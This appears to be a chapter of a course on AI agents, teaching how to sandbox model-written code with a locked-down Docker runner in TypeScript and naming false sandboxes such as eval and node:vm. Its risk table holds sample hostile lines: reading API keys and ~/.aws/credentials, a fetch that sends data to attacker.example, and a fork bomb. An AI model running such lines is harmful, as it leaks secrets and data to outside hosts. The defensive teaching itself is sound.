deep: true

---

# Sandboxing

This deep dive builds on [Least privilege](info:least-privilege) and [Prompt injection](info:prompt-injection). You can skip it: none of the course's agents run model-written code. Continue with [Approvals](info:approvals), and come back before you give a model a code runner.

Sometimes the best tool you can give a model is a code runner. Larkspur's analysts want to ask "which products had the most damage returns last quarter?" and get a computed answer, not a guess. Models are good at writing a short script for that kind of question, and much worse at doing the arithmetic in their heads ([Model limits](info:model-limits)).

But code the model writes is **untrusted code**. It can be wrong in ways that delete files or loop forever. And if any untrusted text reached the context, it can be code an attacker asked for ([Prompt injection](info:prompt-injection)). Running it needs a **sandbox**: an environment where the code can do its job and nothing else.

## What a sandbox has to stop

Think about what a script could do on your server, and take each away:

| Risk | Example | Control |
|---|---|---|
| Reading secrets | `process.env.ANTHROPIC_API_KEY`, `~/.aws/credentials` | separate process and filesystem, no secrets passed in |
| Sending data out | `fetch("https://attacker.example", { body: data })` | no network |
| Changing your system | deleting files, installing a backdoor | read-only filesystem, non-root user |
| Using up resources | `while (true) {}`, a 50 GB array, a fork bomb | time, memory, CPU and process limits |
| Flooding your app | printing a gigabyte of output | output size limit |

## Things that are not sandboxes

The first ideas in Node.js are all wrong:

- **`eval(code)` or `new Function(code)`** runs the code inside your server process, with access to everything your server has.
- **The `node:vm` module** looks like isolation but isn't. The Node.js documentation says plainly that it is not a security mechanism and must not be used to run untrusted code.
- **`child_process.exec(code)`** in a subprocess on the same machine has your server's user, files, network and environment variables.
- **Node's permission model** (`node --permission`) restricts what a script can touch, which is useful as an extra layer for code you trust. Node's docs say it doesn't protect against malicious code.

```warn header="'It's only for internal analysts'"
Internal tools read external data too: customer emails, product reviews, uploaded spreadsheets. An injected instruction in any of them can reach a code-writing agent. Sandbox model-generated code wherever it runs.
```

## A container sandbox

A container with tight settings is a practical sandbox for many teams. Here is a runner that executes a JavaScript program in a fresh Docker container and throws the container away afterwards:

```ts
import { spawn, execFile } from "node:child_process";
import { randomUUID } from "node:crypto";

const IMAGE = "node:24-alpine";
const MAX_OUTPUT = 64 * 1024;   // bytes

type RunResult = { exitCode: number | null; stdout: string; stderr: string; timedOut: boolean };

function runInSandbox(code: string, timeoutMs = 10_000): Promise<RunResult> {
  const name = `sandbox-${randomUUID()}`;
  const args = [
    "run", "--rm", "-i", "--name", name,
    "--network", "none",                        // no way to send data out
    "--read-only", "--tmpfs", "/tmp:size=16m",  // nothing persists
    "--memory", "256m", "--cpus", "0.5",        // resource limits
    "--pids-limit", "64",                       // no fork bombs
    "--cap-drop", "ALL", "--security-opt", "no-new-privileges",
    "--user", "65534:65534",                    // not root inside the container
    IMAGE, "node", "-",                         // the program arrives on stdin
  ];

  return new Promise((resolve) => {
    const child = spawn("docker", args, { env: { PATH: process.env.PATH } });   // no secrets passed on
    let stdout = "";
    let stderr = "";
    let timedOut = false;

    child.stdout.on("data", (chunk) => { if (stdout.length < MAX_OUTPUT) stdout += chunk; });
    child.stderr.on("data", (chunk) => { if (stderr.length < MAX_OUTPUT) stderr += chunk; });

    const timer = setTimeout(() => {
      timedOut = true;
      // Killing the docker client doesn't stop the container: kill the container itself.
      execFile("docker", ["kill", name], () => {});
    }, timeoutMs);

    child.on("close", (exitCode) => {
      clearTimeout(timer);
      resolve({
        exitCode,
        stdout: stdout.slice(0, MAX_OUTPUT),
        stderr: stderr.slice(0, MAX_OUTPUT),
        timedOut,
      });
    });

    child.stdin.end(code);
  });
}

console.log(await runInSandbox("console.log((249 * 0.18).toFixed(2))"));
console.log(await runInSandbox("while (true) {}", 5_000));
```

The output, once the image is downloaded:

```
{ exitCode: 0, stdout: '44.82\n', stderr: '', timedOut: false }
{ exitCode: 137, stdout: '', stderr: '', timedOut: true }
```

The infinite loop was stopped after 5 seconds; exit code 137 means the process was killed. Each flag in `args` maps to a row in the risk table. A few details are easy to get wrong:

- **The program goes in through stdin**, not as a command-line argument or a mounted directory of your files. If the code needs data, such as an export of returns, mount just that file read-only (`-v /path/returns.csv:/data/returns.csv:ro`).
- **Killing the `docker` client doesn't stop the container.** The container keeps running if you only kill the child process. That's why the runner names each container and calls `docker kill` on timeout.
- **The environment is empty except `PATH`.** By default, `spawn` passes your whole environment on, including API keys. Docker doesn't forward it into the container, but don't rely on every future change to the code keeping it that way.
- **Output is capped and untrusted.** The script's output goes back to the model as a `tool_result`. Treat it like any other tool output: limited in size, and never as instructions.

```smart header="How strong is a container?"
Containers share the host's kernel, so a kernel vulnerability can let code escape. For code from your own model on your own data, a locked-down container is a common, reasonable choice. For hostile multi-tenant workloads, such as running code from many customers' agents on shared machines, use stronger isolation: a user-space kernel such as gVisor, or microVMs such as Firecracker, usually through a hosted sandbox service. Whatever you pick, the same limits apply: no network, no secrets, small resources, short life.
```

## If the code needs the network

Sometimes the script really needs to call something, for example your internal returns API. Don't open the network. In order of preference:

1. **Fetch the data first, outside the sandbox**, and pass it in as a file. The sandbox stays offline.
2. **Expose one narrow endpoint** through a proxy that allows only that host and path, with a read-only, short-lived credential.

Never give the sandbox general internet access together with private data. That's the "send data out" leg of the danger [Prompt injection](info:prompt-injection) described.

## Let someone else run the sandbox

Running sandboxes well is real operational work: image updates, cleanup, capacity, monitoring for escapes. Hosted options remove most of it.

Anthropic's **code execution tool** is a server-side tool: you add it to `tools`, and Claude writes and runs code in an Anthropic-hosted container, which has no internet access. You don't execute anything yourself. The container runs Python with common data libraries rather than Node.js, which suits analysis tasks. Look up the current tool version and container limits in the [code execution tool docs](https://platform.claude.com/docs/en/agents-and-tools/tool-use/code-execution-tool) before using it; tool versions change.

Several other companies offer sandboxes as a service, typically built on microVMs. When comparing, check isolation technology, network controls, start-up time, and where your data goes.

## Summary

- Code a model writes is untrusted code. Run it only in a sandbox.
- `eval`, `new Function`, `node:vm`, plain child processes and Node's permission model are not sandboxes for untrusted code.
- A locked-down container (no network, read-only filesystem, non-root, memory, CPU, process and time limits, capped output, no secrets) is a practical baseline.
- Kill the container, not just the client process, on timeout.
- Keep the sandbox offline: pass data in as files. If a network call is unavoidable, allow one endpoint through a proxy.
- For hostile or multi-tenant workloads, use stronger isolation (gVisor, microVMs) or a hosted sandbox, such as Anthropic's code execution tool.
